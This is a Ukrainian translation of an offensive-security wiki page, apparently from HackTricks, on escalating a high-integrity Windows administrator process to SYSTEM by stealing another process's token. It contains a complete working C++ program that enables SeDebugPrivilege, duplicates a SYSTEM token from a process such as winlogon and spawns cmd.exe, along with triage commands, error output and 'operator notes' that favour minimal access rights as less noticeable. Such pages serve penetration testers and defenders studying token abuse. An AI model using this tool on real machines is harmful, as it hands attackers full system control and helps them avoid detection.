# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate від високого до системного рівня

{{#include ../../banners/hacktricks-training.md}}

Ця сторінка присвячена **ручному** способу переходу від **процесу адміністратора з високим рівнем цілісності** до **`NT AUTHORITY\SYSTEM`** шляхом **відкриття незахищеного системного процесу, дублювання його токена та запуску дочірнього процесу з цим токеном**.

Якщо у вас є лише **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** , але ви **не можете відкрити відповідний системний процес**, зазвичай надійніший шлях — **Potato / іменований канал** :

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Якщо вам потрібен не просто `SYSTEM`, а **токен SYSTEM із якомога більшою кількістю привілеїв**, також перевірте:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Швидке сортування

Перш ніж намагатися викрасти токен, швидко перевірте контекст:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Практичні примітки:

- Токена адміністратора з **високим рівнем цілісності** зазвичай достатньо, щоб **увімкнути `SeDebugPrivilege`** і відкрити багато незахищених системних процесів.
- Для **`CreateProcessWithTokenW` потрібен `SeImpersonatePrivilege`** у процесу-виклику. Якщо цей API завершується помилкою `1314`, після дублювання основного системного токена скористайтеся `CreateProcessAsUserW`.
- У сучасних версіях Windows **`lsass.exe` часто не підходить як ціль** , оскільки **захист LSA / PPL** блокує доступ навіть адміністраторам із `SeDebugPrivilege`. Надавайте перевагу **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** або ранньому **`svchost.exe`** , що працює від імені SYSTEM.
- Не кожен системний процес має однаково корисний токен. Якщо ви отримали SYSTEM, але помітили, що деяких привілеїв бракує, спробуйте інший системний процес, а не вважайте, що метод не працює.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Ретельно вибирайте PID

Найпростіший спосіб забезпечити надійну роботу — **вибрати системний процес, чий DACL справді дозволяє адміністраторам переглядати процес і дублювати його токен**.

Спочатку варто перевірити:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- деякі ранні екземпляри `svchost.exe`, що працюють від імені SYSTEM

За замовчуванням уникайте:

- `lsass.exe` на вузлах, де ввімкнено **RunAsPPL / захист LSA**
- захищених або критично важливих для безпеки процесів, які повертають `Access denied` навіть після ввімкнення `SeDebugPrivilege`

Переглянути кандидатів на процес і їхні токени та ACL можна за допомогою **Process Explorer** або **Process Hacker** , запущених із підвищеними правами.

### <span class="translation-source-anchor" id="code"></span>Код

Наведений нижче код узято зі [статті про токени доступу](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Він приймає **ідентифікатор процесу як аргумент** і запускає командну оболонку **від імені користувача** цього процесу.<sup>[[3]](#references)</sup>\
Працюючи в процесі з високим рівнем цілісності, ви можете **вказати PID процесу, що працює від імені System** (наприклад, `winlogon`, `wininit`) і запустити `cmd.exe` від імені SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Корисні примітки щодо API та прав доступу

У прикладі використовується `MAXIMUM_ALLOWED`, але для реальних операцій варто пам’ятати про мінімально необхідні права:

- Для `OpenProcessToken()` потрібно лише, щоб **дескриптор процесу** було відкрито з правом **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Для використання `CreateProcessWithTokenW()` **дескриптор основного токена** має права **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` має створити **основний токен** (`TokenPrimary`), а не лише токен імітації.
- Якщо ви вже імітуєте SYSTEM, але `CreateProcessWithTokenW()` усе ще завершується помилкою `1314`, спробуйте натомість `CreateProcessAsUserW()`.

Це означає, що **зазвичай немає потреби відкривати цільовий процес із правом `PROCESS_ALL_ACCESS` — це надмірне й помітніше, ніж запит лише прав, потрібних для отримання токена** .

## <span class="translation-source-anchor" id="error"></span>Помилка

Іноді спроба імітувати System не спрацьовує, і з’являється повідомлення такого зразка:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Це означає, що навіть за високого рівня цілісності **у вас недостатньо прав** для роботи з цим процесом/токеном.\
Перевірмо поточні права адміністратора для процесів `svchost.exe` за допомогою **Process Explorer** (або **Process Hacker**):

1. Виберіть процес `svchost.exe`
2. Клацніть правою кнопкою миші --> «Властивості»
3. На вкладці «Безпека» натисніть кнопку «Дозволи» внизу праворуч
4. Натисніть «Додатково»
5. Виберіть «Адміністратори» й натисніть «Змінити»
6. Натисніть «Показати додаткові дозволи»

![Код — помилка: 6. Натисніть «Показати додаткові дозволи»](<../../images/image (437).png>)

На попередньому зображенні показано всі права групи «Адміністратори» щодо вибраного процесу (як видно на прикладі `svchost.exe`, вони мають лише право «Запит»)

Перегляньте права групи «Адміністратори» щодо `winlogon.exe`:

![Код — помилка: перегляньте права групи «Адміністратори» щодо winlogon.exe](<../../images/image (1102).png>)

У цьому процесі група «Адміністратори» може «Читати пам’ять» і «Читати дозволи», що, ймовірно, дає адміністраторам змогу імітувати токен, який використовує цей процес.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Поширені причини помилок

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: DACL процесу блокує доступ або цільовий процес є **захищеним/PPL**. Виберіть інший процес SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: дескриптор вашого токена відкрито без достатніх прав або DACL цільового токена забороняє його дублювання.
- **`CreateProcessWithTokenW()` -> `1314`**: у викликача наразі не ввімкнено **`SeImpersonatePrivilege`** . Спробуйте спершу ввімкнути цей привілей або скористайтеся `CreateProcessAsUserW()` з дубльованим первинним токеном.
- **`CreateProcessWithTokenW()` -> `1326`** після попередніх невдалих спроб: зазвичай це означає, що не вдалося виконати попереднє дублювання токена або імперсонацію, тож немає придатного первинного токена для запуску дочірнього процесу.

## <span class="translation-source-anchor" id="operator-notes"></span>Примітки для оператора

- Цей метод чудово підходить, коли ви вже маєте **права локального адміністратора та високий рівень цілісності** і вам потрібен швидкий ручний спосіб отримати SYSTEM без запуску служби чи ланцюжка примусового з’єднання через іменований канал.
- У захищених середовищах Windows 11 / Server **захист LSA трапляється дедалі частіше**, тому сценарій, який передбачає, що `lsass.exe` завжди доступний для читання, ненадійний. **`winlogon.exe` / `wininit.exe` / `services.exe` зазвичай є кращими варіантами для першої спроби**.<sup>[[2]](#references)</sup>
- Якщо ви опинилися в контексті **облікового запису служби** , а не на робочому столі адміністратора з підвищеними правами, **сімейство Potato** зазвичай підійде краще, ніж цей метод.



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: використання токенів Windows для компрометації Active Directory без доступу до LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Розуміння токенів процесів та їх використання — частина II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
